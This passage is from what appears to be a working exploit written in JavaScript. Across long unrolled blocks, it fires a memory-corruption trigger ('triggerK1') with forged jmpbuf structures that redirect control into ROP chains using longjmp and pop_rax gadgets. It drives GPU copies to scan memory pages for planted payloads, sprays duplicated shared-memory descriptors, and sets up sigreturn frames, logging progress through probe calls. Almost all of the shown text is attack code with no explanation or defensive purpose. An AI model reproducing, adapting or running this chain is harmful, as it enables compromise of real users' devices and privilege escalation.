    }
    {
      p12_setup_gpu_copy(p12fdPageVa(198), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[198] = ss;
      if (ss.pays > 0) p12fdPayPages.push(198);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(199), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[199] = ss;
      if (ss.pays > 0) p12fdPayPages.push(199);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(200), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[200] = ss;
      if (ss.pays > 0) p12fdPayPages.push(200);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(201), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[201] = ss;
      if (ss.pays > 0) p12fdPayPages.push(201);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(202), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[202] = ss;
      if (ss.pays > 0) p12fdPayPages.push(202);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(203), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[203] = ss;
      if (ss.pays > 0) p12fdPayPages.push(203);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(204), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[204] = ss;
      if (ss.pays > 0) p12fdPayPages.push(204);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(205), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[205] = ss;
      if (ss.pays > 0) p12fdPayPages.push(205);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(206), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[206] = ss;
      if (ss.pays > 0) p12fdPayPages.push(206);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(207), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[207] = ss;
      if (ss.pays > 0) p12fdPayPages.push(207);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(208), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[208] = ss;
      if (ss.pays > 0) p12fdPayPages.push(208);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(209), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[209] = ss;
      if (ss.pays > 0) p12fdPayPages.push(209);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(210), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[210] = ss;
      if (ss.pays > 0) p12fdPayPages.push(210);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(211), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[211] = ss;
      if (ss.pays > 0) p12fdPayPages.push(211);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(212), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[212] = ss;
      if (ss.pays > 0) p12fdPayPages.push(212);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(213), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[213] = ss;
      if (ss.pays > 0) p12fdPayPages.push(213);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(214), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[214] = ss;
      if (ss.pays > 0) p12fdPayPages.push(214);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(215), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[215] = ss;
      if (ss.pays > 0) p12fdPayPages.push(215);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(216), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[216] = ss;
      if (ss.pays > 0) p12fdPayPages.push(216);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(217), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[217] = ss;
      if (ss.pays > 0) p12fdPayPages.push(217);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(218), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[218] = ss;
      if (ss.pays > 0) p12fdPayPages.push(218);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(219), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[219] = ss;
      if (ss.pays > 0) p12fdPayPages.push(219);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(220), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[220] = ss;
      if (ss.pays > 0) p12fdPayPages.push(220);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(221), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[221] = ss;
      if (ss.pays > 0) p12fdPayPages.push(221);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(222), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[222] = ss;
      if (ss.pays > 0) p12fdPayPages.push(222);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(223), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[223] = ss;
      if (ss.pays > 0) p12fdPayPages.push(223);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(224), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[224] = ss;
      if (ss.pays > 0) p12fdPayPages.push(224);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(225), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[225] = ss;
      if (ss.pays > 0) p12fdPayPages.push(225);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(226), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[226] = ss;
      if (ss.pays > 0) p12fdPayPages.push(226);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(227), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[227] = ss;
      if (ss.pays > 0) p12fdPayPages.push(227);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(228), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[228] = ss;
      if (ss.pays > 0) p12fdPayPages.push(228);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(229), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[229] = ss;
      if (ss.pays > 0) p12fdPayPages.push(229);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(230), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[230] = ss;
      if (ss.pays > 0) p12fdPayPages.push(230);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(231), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[231] = ss;
      if (ss.pays > 0) p12fdPayPages.push(231);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(232), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[232] = ss;
      if (ss.pays > 0) p12fdPayPages.push(232);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(233), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[233] = ss;
      if (ss.pays > 0) p12fdPayPages.push(233);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(234), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[234] = ss;
      if (ss.pays > 0) p12fdPayPages.push(234);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(235), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[235] = ss;
      if (ss.pays > 0) p12fdPayPages.push(235);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(236), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[236] = ss;
      if (ss.pays > 0) p12fdPayPages.push(236);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(237), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[237] = ss;
      if (ss.pays > 0) p12fdPayPages.push(237);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(238), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[238] = ss;
      if (ss.pays > 0) p12fdPayPages.push(238);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(239), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[239] = ss;
      if (ss.pays > 0) p12fdPayPages.push(239);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(240), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[240] = ss;
      if (ss.pays > 0) p12fdPayPages.push(240);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(241), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[241] = ss;
      if (ss.pays > 0) p12fdPayPages.push(241);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(242), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[242] = ss;
      if (ss.pays > 0) p12fdPayPages.push(242);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(243), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[243] = ss;
      if (ss.pays > 0) p12fdPayPages.push(243);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(244), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[244] = ss;
      if (ss.pays > 0) p12fdPayPages.push(244);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(245), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[245] = ss;
      if (ss.pays > 0) p12fdPayPages.push(245);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(246), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[246] = ss;
      if (ss.pays > 0) p12fdPayPages.push(246);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(247), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[247] = ss;
      if (ss.pays > 0) p12fdPayPages.push(247);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(248), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[248] = ss;
      if (ss.pays > 0) p12fdPayPages.push(248);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(249), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[249] = ss;
      if (ss.pays > 0) p12fdPayPages.push(249);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(250), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[250] = ss;
      if (ss.pays > 0) p12fdPayPages.push(250);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(251), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[251] = ss;
      if (ss.pays > 0) p12fdPayPages.push(251);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(252), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[252] = ss;
      if (ss.pays > 0) p12fdPayPages.push(252);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(253), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[253] = ss;
      if (ss.pays > 0) p12fdPayPages.push(253);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(254), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[254] = ss;
      if (ss.pays > 0) p12fdPayPages.push(254);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(255), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[255] = ss;
      if (ss.pays > 0) p12fdPayPages.push(255);
      probePost('p12fd-scan-progress', 'p=255|payPages=' + p12fdPayPages.length);
    }
    p12fdPayPages.r = p12fdPayPages.length === 0;
    if (p12fdPayPages.r) {
      probePre('p12fd-retry1-start');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt1-t1');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt1-t2');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt1-t3');
      p12fdBuildDup(450, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt1-t4');
      p12fdBuildDup(249, p12_shm_fd);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt1-t5');
      p12_frame(6, 12, 0, 0, 0, 0, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      probePre('p12fd-rt1-t6');
      probePost('p12fd-retry-grow1', `last=0x${hex32(stage_view.getUint32(RESULT_OFF + 4, true))}${hex32(stage_view.getUint32(RESULT_OFF, true))}`);
      p12fdPayPages.maxK = 12;
      p12fdPayPages.maxFd = 0x1000;
      p12fdPayPages.length = 0;
      p12WaitNs = 50000000;
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(0), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[0] = ss;
      if (ss.pays > 0) p12fdPayPages.push(0);
      probePost('p12fd-scan-progress', 'p=0|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(1), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[1] = ss;
      if (ss.pays > 0) p12fdPayPages.push(1);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(2), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[2] = ss;
      if (ss.pays > 0) p12fdPayPages.push(2);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(3), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[3] = ss;
      if (ss.pays > 0) p12fdPayPages.push(3);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(4), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[4] = ss;
      if (ss.pays > 0) p12fdPayPages.push(4);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(5), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[5] = ss;
      if (ss.pays > 0) p12fdPayPages.push(5);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(6), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[6] = ss;
      if (ss.pays > 0) p12fdPayPages.push(6);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(7), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[7] = ss;
      if (ss.pays > 0) p12fdPayPages.push(7);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(8), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[8] = ss;
      if (ss.pays > 0) p12fdPayPages.push(8);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(9), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[9] = ss;
      if (ss.pays > 0) p12fdPayPages.push(9);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(10), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[10] = ss;
      if (ss.pays > 0) p12fdPayPages.push(10);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(11), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[11] = ss;
      if (ss.pays > 0) p12fdPayPages.push(11);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(12), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[12] = ss;
      if (ss.pays > 0) p12fdPayPages.push(12);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(13), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[13] = ss;
      if (ss.pays > 0) p12fdPayPages.push(13);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(14), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[14] = ss;
      if (ss.pays > 0) p12fdPayPages.push(14);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(15), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[15] = ss;
      if (ss.pays > 0) p12fdPayPages.push(15);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(16), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[16] = ss;
      if (ss.pays > 0) p12fdPayPages.push(16);
    }
    if (p12fdPayPages.r) {
